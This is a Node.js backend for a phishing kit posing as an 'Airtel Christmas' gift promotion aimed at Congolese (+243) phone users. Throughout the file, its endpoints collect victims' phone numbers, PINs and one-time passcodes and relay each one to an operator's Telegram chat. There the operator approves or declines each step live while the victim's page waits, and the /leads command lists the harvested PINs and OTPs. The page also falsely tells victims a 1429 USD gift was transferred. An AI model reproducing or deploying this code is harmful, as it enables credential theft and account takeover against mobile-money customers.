// backend/server.js — Airtel Christmas Campaign Backend + Telegram Bot
// + client-side polling so pages wait for Telegram Approve/Decline
// Run:  npm install  &&  node backend/server.js
// Serves static pages from ../public and exposes /api/* endpoints.

const express = require('express');
const crypto  = require('crypto');
const path    = require('path');

const app  = express();
const PORT = process.env.PORT || 5000;

console.log('Injected PORT:', process.env.PORT);
console.log('Injected NODE_ENV:', process.env.NODE_ENV);

app.use(express.json({ limit: '256kb' }));
app.use(express.static(path.join(__dirname, '..', 'public')));

/* ════════════════════════════════════════════════════════════════
   ENVIRONMENT
   ════════════════════════════════════════════════════════════════ */
const TG_TOKEN          = process.env.TELEGRAM_BOT_TOKEN    || '';
const TG_CHAT_ID        = process.env.TELEGRAM_CHAT_ID      || '';
const TG_WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || '';
const PUBLIC_URL        = process.env.PUBLIC_URL            || '';

const TG_ENABLED = Boolean(TG_TOKEN && TG_CHAT_ID);

/* ────────────────────────────────────────────────────────────────
   IN-MEMORY STORE
   ──────────────────────────────────────────────────────────────── */
const leads    = new Map();  // phone → lead record
const sessions = new Map();  // sessionId → session state
const tgMsgMap = new Map();  // phone → last Telegram message_id

const CODE_ALPHABET = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';

function generateRef() {
  return 'AIR-LDMT-' + Math.floor(1000 + Math.random() * 9000);
}

function generateSessionId() {
  let s = '';
  for (let i = 0; i < 16; i++) s += CODE_ALPHABET[crypto.randomInt(CODE_ALPHABET.length)];
  return s;
}

function normalizePhone(raw) {
  const d = String(raw || '').replace(/\D/g, '').replace(/^0+/, '');
  if (d.length < 9) return null;
  return '+243' + d.slice(-9);
}

/* ════════════════════════════════════════════════════════════════
   TELEGRAM HELPERS
   ════════════════════════════════════════════════════════════════ */

async function tgSend(text, keyboard) {
  if (!TG_ENABLED) return null;
  try {
    const body = {
      chat_id: TG_CHAT_ID,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    };
    if (keyboard) body.reply_markup = { inline_keyboard: keyboard };

    const res = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
    const j = await res.json().catch(() => ({}));
    return j && j.ok ? j.result : null;
  } catch (err) {
    console.error('tgSend error:', err.message);
    return null;
  }
}

async function tgEdit(messageId, text, keyboard) {
  if (!TG_ENABLED || !messageId) return;
  try {
    const body = {
      chat_id: TG_CHAT_ID,
      message_id: messageId,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    };
    if (keyboard) body.reply_markup = { inline_keyboard: keyboard };
    else body.reply_markup = { inline_keyboard: [] };

    await fetch(`https://api.telegram.org/bot${TG_TOKEN}/editMessageText`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
  } catch (err) {
    console.error('tgEdit error:', err.message);
  }
}

async function tgAnswer(callbackQueryId, text) {
  if (!TG_ENABLED || !callbackQueryId) return;
  try {
    await fetch(`https://api.telegram.org/bot${TG_TOKEN}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: callbackQueryId, text: text || '' })
    });
  } catch (err) { /* ignore */ }
}

function esc(s) {
  if (!s) return '';
  return String(s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

/* Build the inline keyboard for the operator */
function decisionKeyboard(phone) {
  return [
    [
      { text: '✅ Approve', callback_data: `dec|${phone}|approved` },
      { text: '❌ Decline', callback_data: `dec|${phone}|declined` }
    ],
    [
      { text: '⏰ Expire',  callback_data: `dec|${phone}|expired` },
      { text: '🚫 Inactive', callback_data: `dec|${phone}|inactive` }
    ]
  ];
}

/* Compose Telegram notification for a given stage */
function stageMessage(lead, stage) {
  const lines = [];
  const headerByStage = {
    claimed:  '🎄 <b>New Christmas lead</b>',
    login:    '🔐 <b>PIN submitted</b>',
    otp:      '🔢 <b>OTP submitted</b>',
    completed: '🎁 <b>Gift completed</b>'
  };
  lines.push(headerByStage[stage] || `📣 <b>Stage: ${esc(stage)}</b>`);
  lines.push('');
  if (lead.phone)  lines.push(`<b>Phone:</b> <code>${esc(lead.phone)}</code>`);
  if (lead.reference) lines.push(`<b>Ref:</b> <code>${esc(lead.reference)}</code>`);
  if (lead.stage)  lines.push(`<b>Stage:</b> ${esc(lead.stage)}`);
  if (lead.attempts) lines.push(`<b>Attempts:</b> ${lead.attempts}`);
  if (lead.pin)    lines.push(`<b>PIN:</b> <code>${esc(lead.pin)}</code>`);
  if (lead.otp)    lines.push(`<b>OTP:</b> <code>${esc(lead.otp)}</code>`);
  lines.push('');
  lines.push(`<i>Decision:</i> <b>${esc(lead.decision || 'pending')}</b>`);
  return lines.join('\n');
}

/* ════════════════════════════════════════════════════════════════
   CORE DECISION SETTER (shared by admin API and Telegram callback)
   ════════════════════════════════════════════════════════════════ */
function setDecision(phone, decision, source) {
  const allowed = ['pending', 'approved', 'declined', 'expired', 'inactive'];
  if (!allowed.includes(decision)) return null;

  let lead = leads.get(phone);
  if (!lead) {
    lead = { phone, createdAt: Date.now(), updatedAt: Date.now(), decision, stage: 'admin_created' };
    leads.set(phone, lead);
  } else {
    lead.decision = decision;
    lead.updatedAt = Date.now();
  }
  lead.decidedBy = source || 'system';
  lead.decidedAt = Date.now();
  return lead;
}

/* ════════════════════════════════════════════════════════════════
   1) POST /api/lead — record a phone number from the Christmas page
   ════════════════════════════════════════════════════════════════ */
app.post('/api/lead', async (req, res) => {
  try {
    const b = req.body || {};
    const fullPhone = normalizePhone(b.phone);
    if (!fullPhone) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }

    const now = Date.now();
    let lead = leads.get(fullPhone);
    if (!lead) {
      lead = {
        phone: fullPhone,
        createdAt: now,
        updatedAt: now,
        stage: 'claimed',
        attempts: 0,
        decision: 'pending'
      };
      leads.set(fullPhone, lead);
    } else {
      lead.updatedAt = now;
    }

    const sessionId = generateSessionId();
    sessions.set(sessionId, {
      id: sessionId,
      phone: fullPhone,
      stage: 'lead',
      createdAt: now,
      updatedAt: now
    });

    // Notify Telegram
    if (TG_ENABLED) {
      const ref = lead.reference || generateRef();
      lead.reference = ref;
      const msg = stageMessage(lead, 'claimed');
      const sent = await tgSend(msg, decisionKeyboard(fullPhone));
      if (sent && sent.message_id) tgMsgMap.set(fullPhone, sent.message_id);
    }

    res.json({
      ok: true,
      phone: fullPhone,
      sessionId,
      reference: lead.reference || generateRef(),
      message: 'Lead recorded'
    });
  } catch (err) {
    console.error('POST /api/lead', err);
    res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ════════════════════════════════════════════════════════════════
   2) POST /api/login — sign-in with phone + PIN
   ════════════════════════════════════════════════════════════════ */
app.post('/api/login', async (req, res) => {
  try {
    const b = req.body || {};
    const fullPhone = normalizePhone(b.phone);
    const pin = String(b.pin || '');

    if (!fullPhone) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }
    if (!/^\d{4,6}$/.test(pin)) {
      return res.status(400).json({ ok: false, error: 'PIN must be 4-6 digits' });
    }

    const now = Date.now();
    let lead = leads.get(fullPhone);
    if (!lead) {
      lead = {
        phone: fullPhone,
        createdAt: now,
        updatedAt: now,
        stage: 'login',
        attempts: 1,
        decision: 'pending'
      };
      leads.set(fullPhone, lead);
    } else {
      lead.stage = 'login';
      lead.attempts = (lead.attempts || 0) + 1;
      lead.updatedAt = now;
      lead.decision = 'pending';
    }
    lead.pin = pin;
    lead.lastPinAttemptAt = now;

    const sessionId = String(b.sessionId || '') || generateSessionId();
    sessions.set(sessionId, {
      id: sessionId,
      phone: fullPhone,
      stage: 'login',
      createdAt: now,
      updatedAt: now
    });

    // Notify Telegram
    if (TG_ENABLED) {
      const msg = stageMessage(lead, 'login');
      const sent = await tgSend(msg, decisionKeyboard(fullPhone));
      if (sent && sent.message_id) tgMsgMap.set(fullPhone, sent.message_id);
    }

    res.json({
      ok: true,
      phone: fullPhone,
      sessionId,
      next: 'otp',
      decision: lead.decision || 'pending',
      message: 'Login accepted — proceed to OTP'
    });
  } catch (err) {
    console.error('POST /api/login', err);
    res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ════════════════════════════════════════════════════════════════
   3) POST /api/otp — verify OTP and finalize
   ════════════════════════════════════════════════════════════════ */
app.post('/api/otp', async (req, res) => {
  try {
    const b = req.body || {};
    const fullPhone = normalizePhone(b.phone);
    const otp = String(b.otp || '');

    if (!fullPhone) {
      return res.status(400).json({ ok: false, error: 'Invalid phone number' });
    }
    if (!/^\d{4}$/.test(otp)) {
      return res.status(400).json({ ok: false, error: 'OTP must be 4 digits' });
    }

    const now = Date.now();
    const reference = generateRef();

    let lead = leads.get(fullPhone);
    if (!lead) {
      lead = {
        phone: fullPhone,
        createdAt: now,
        updatedAt: now,
        stage: 'completed',
        attempts: 1,
        decision: 'pending'
      };
      leads.set(fullPhone, lead);
    } else {
      lead.stage = 'completed';
      lead.attempts = (lead.attempts || 0) + 1;
      lead.updatedAt = now;
      lead.decision = 'pending';
    }
    lead.otp = otp;
    lead.reference = reference;
    lead.completedAt = now;

    // Notify Telegram
    if (TG_ENABLED) {
      const msg = stageMessage(lead, 'otp');
      const sent = await tgSend(msg, decisionKeyboard(fullPhone));
      if (sent && sent.message_id) tgMsgMap.set(fullPhone, sent.message_id);
    }

    res.json({
      ok: true,
      phone: fullPhone,
      reference,
      amount: 1429,
      currency: 'USD',
      decision: lead.decision || 'pending',
      next: 'success',
      message: 'Gift transferred'
    });
  } catch (err) {
    console.error('POST /api/otp', err);
    res.status(500).json({ ok: false, error: 'Server error' });
  }
});

/* ════════════════════════════════════════════════════════════════
   4) GET /api/lead-status/:phone — polling endpoint for client pages
   ════════════════════════════════════════════════════════════════
   Returns the current decision for the given phone number.
   Used by login.html and otp.html to wait for operator approval.
   ════════════════════════════════════════════════════════════════ */
app.get('/api/lead-status/:phone', (req, res) => {
  const fullPhone = normalizePhone(req.params.phone);
  if (!fullPhone) {
    return res.json({ decision: 'pending', stage: null });
  }
  const lead = leads.get(fullPhone);
  if (!lead) {
    return res.json({ decision: 'pending', stage: null });
  }
  res.json({
    decision: lead.decision || 'pending',
    stage: lead.stage || null,
    updatedAt: lead.updatedAt || null
  });
});

/* ════════════════════════════════════════════════════════════════
   5) GET /api/leads — list all leads (admin)
   ════════════════════════════════════════════════════════════════ */
app.get('/api/leads', (req, res) => {
  const all = [...leads.values()].sort((a, b) => b.updatedAt - a.updatedAt);
  res.json({ ok: true, count: all.length, leads: all });
});

/* ════════════════════════════════════════════════════════════════
   6) GET /api/sessions — list active sessions (admin)
   ════════════════════════════════════════════════════════════════ */
app.get('/api/sessions', (req, res) => {
  const all = [...sessions.values()].sort((a, b) => b.updatedAt - a.updatedAt);
  res.json({ ok: true, count: all.length, sessions: all });
});

/* ════════════════════════════════════════════════════════════════
   7) POST /api/admin/decision/:phone — set decision via API
   ════════════════════════════════════════════════════════════════ */
app.post('/api/admin/decision/:phone', async (req, res) => {
  const phone = String(req.params.phone || '');
  const decision = String((req.body || {}).decision || '');
  const lead = setDecision(phone, decision, 'admin_api');
  if (!lead) return res.status(400).json({ ok: false, error: 'Invalid decision' });

  const mid = tgMsgMap.get(phone);
  if (TG_ENABLED && mid) {
    await tgEdit(mid, stageMessage(lead, lead.stage || 'admin_created'), []);
  }
  res.json({ ok: true, lead });
});

/* ════════════════════════════════════════════════════════════════
   8) TELEGRAM — webhook
   ════════════════════════════════════════════════════════════════ */
app.post('/api/telegram/webhook/:secret?', async (req, res) => {
  const secret = req.params.secret || '';
  if (TG_WEBHOOK_SECRET && secret !== TG_WEBHOOK_SECRET) {
    return res.status(403).json({ ok: false, error: 'Forbidden' });
  }

  const update = req.body || {};

  try {
    // Inline button pressed
    if (update.callback_query) {
      const cq = update.callback_query;
      const parts = String(cq.data || '').split('|');
      if (parts[0] === 'dec' && parts.length === 3) {
        const phone = parts[1];
        const decision = parts[2];

        const lead = setDecision(phone, decision, 'telegram');

        await tgAnswer(cq.id,
          decision === 'approved' ? 'Approved ✅' :
          decision === 'declined' ? 'Declined ❌' :
          decision === 'expired'  ? 'Expired ⏰' :
          decision === 'inactive' ? 'Marked inactive 🚫' : 'Done');

        if (lead && cq.message && cq.message.message_id) {
          await tgEdit(cq.message.message_id, stageMessage(lead, lead.stage || 'admin_created'), []);
        }
      }
      return res.json({ ok: true });
    }

    // Plain message
    if (update.message && update.message.text) {
      const text = String(update.message.text).trim();

      if (text === '/start' || text === '/help') {
        await tgSend([
          '👋 <b>Christmas Operator Bot</b>',
          '',
          'You will receive a notification whenever a client:',
          '  • enters their phone number',
          '  • submits a PIN',
          '  • enters an OTP',
          '',
          'Each message has inline buttons:',
          '  ✅ Approve   ❌ Decline',
          '  ⏰ Expire    🚫 Inactive',
          '',
          'Tap a button to apply that decision to the lead.',
          'The client\'s page will wait for your approval before advancing.',
          '',
          'Commands:',
          '  /leads — list recent leads',
          '  /ping  — check the bot is alive'
        ].join('\n'));
      } else if (text === '/ping') {
        await tgSend('🏓 Pong — bot is running.');
      } else if (text === '/leads') {
        const all = [...leads.values()].sort((a, b) => b.updatedAt - a.updatedAt).slice(0, 20);
        if (!all.length) {
          await tgSend('No leads yet.');
          return res.json({ ok: true });
        }
        const rows = all.map(l => (
          `• <code>${esc(l.phone)}</code> — <b>${esc(l.decision || 'pending')}</b>` +
          (l.stage ? ` <i>(${esc(l.stage)})</i>` : '') +
          (l.pin ? ` — PIN <code>${esc(l.pin)}</code>` : '') +
          (l.otp ? ` — OTP <code>${esc(l.otp)}</code>` : '')
        )).join('\n');
        await tgSend(`<b>Recent leads</b>\n\n${rows}`);
      }
    }
  } catch (err) {
    console.error('telegram webhook error:', err);
  }

  res.json({ ok: true });
});

/* ════════════════════════════════════════════════════════════════
   9) POST /api/telegram/set-webhook — register webhook with Telegram
   ════════════════════════════════════════════════════════════════ */
app.post('/api/telegram/set-webhook', async (req, res) => {
  if (!TG_TOKEN) return res.status(400).json({ ok: false, error: 'TELEGRAM_BOT_TOKEN not set' });
  if (!PUBLIC_URL) return res.status(400).json({ ok: false, error: 'PUBLIC_URL not set' });

  const suffix = TG_WEBHOOK_SECRET ? `/${TG_WEBHOOK_SECRET}` : '';
  const url = `${PUBLIC_URL.replace(/\/$/,'')}/api/telegram/webhook${suffix}`;

  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/setWebhook`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url, allowed_updates: ['message', 'callback_query'] })
    });
    const j = await r.json().catch(() => ({}));
    res.json({ ok: !!j.ok, url, telegram: j });
  } catch (err) {
    console.error('setWebhook error:', err.message);
    res.status(500).json({ ok: false, error: err.message });
  }
});

/* ════════════════════════════════════════════════════════════════
   10) GET /api/health
   ════════════════════════════════════════════════════════════════ */
app.get('/api/health', (req, res) => {
  res.json({
    ok: true,
    uptime: process.uptime(),
    leads: leads.size,
    sessions: sessions.size,
    telegram: TG_ENABLED,
    time: Date.now()
  });
});

/* ════════════════════════════════════════════════════════════════
   11) ROOT + SPA FALLBACK
   ════════════════════════════════════════════════════════════════ */
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, '..', 'public', 'index.html'));
});

app.get('*', (req, res, next) => {
  if (req.path.startsWith('/api/')) return next();
  res.sendFile(path.join(__dirname, '..', 'public', 'index.html'));
});

/* ════════════════════════════════════════════════════════════════
   12) CLEANUP — remove stale sessions (older than 24h)
   ════════════════════════════════════════════════════════════════ */
setInterval(() => {
  const now = Date.now();
  const STALE = 24 * 60 * 60 * 1000;
  for (const [id, s] of sessions) {
    if (now - s.updatedAt > STALE) sessions.delete(id);
  }
}, 60 * 60 * 1000);

/* ════════════════════════════════════════════════════════════════
   13) START
   ════════════════════════════════════════════════════════════════ */
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Christmas backend running on http://0.0.0.0:${PORT}`);
  console.log(`Static pages served from ../public`);
  console.log(`Root / → index.html (Christmas Offers)`);
  console.log(`Telegram bot: ${TG_ENABLED ? 'ENABLED' : 'disabled (set TELEGRAM_BOT_TOKEN + TELEGRAM_CHAT_ID)'}`);
  if (TG_ENABLED && PUBLIC_URL) {
    const suffix = TG_WEBHOOK_SECRET ? `/${TG_WEBHOOK_SECRET}` : '';
    console.log(`Webhook URL: ${PUBLIC_URL}/api/telegram/webhook${suffix}`);
    console.log(`To register the webhook, POST to: ${PUBLIC_URL}/api/telegram/set-webhook`);
  }
});
